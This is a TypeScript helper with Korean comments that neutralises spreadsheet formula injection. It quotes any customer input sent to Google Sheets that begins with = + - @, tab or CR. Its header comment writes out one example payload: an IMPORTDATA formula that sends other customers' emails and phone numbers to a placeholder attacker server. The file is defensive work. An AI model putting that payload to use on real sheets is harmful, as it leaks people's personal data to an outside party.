// 스프레드시트 수식 주입 방어 — 구글 시트로 보내는 고객 입력을 "글자"로만 남긴다.
//
// 공격: 이름·문의 칸에 =IMPORTDATA("https://공격자/?d="&TEXTJOIN(",",1,F2:F500)) 처럼 쓰면, appendRow가 수식으로
// 실행해 다른 고객의 이메일·전화가 공격자 서버로 새 나간다(담당자가 시트를 열 때). = + - @ 탭 CR로 시작하는 문자열 앞에
// 작은따옴표를 붙이면 시트는 글자로 저장하고 따옴표는 화면에 보이지 않는다. (Apps Script 쪽에서도 한 번 더 막는다)

const FORMULA_START = /^[=+\-@\t\r]/;

export function cellSafe(s: string): string {
  return FORMULA_START.test(s) ? `'${s}` : s;
}

/** 객체·배열 안의 모든 문자열에 cellSafe를 적용한 사본 */
export function sheetSafe<T>(v: T): T {
  if (typeof v === 'string') return cellSafe(v) as T;
  if (Array.isArray(v)) return v.map(x => sheetSafe(x)) as T;
  if (v && typeof v === 'object') {
    const out: Record<string, unknown> = {};
    for (const [k, x] of Object.entries(v as Record<string, unknown>)) out[k] = sheetSafe(x);
    return out as T;
  }
  return v;
}
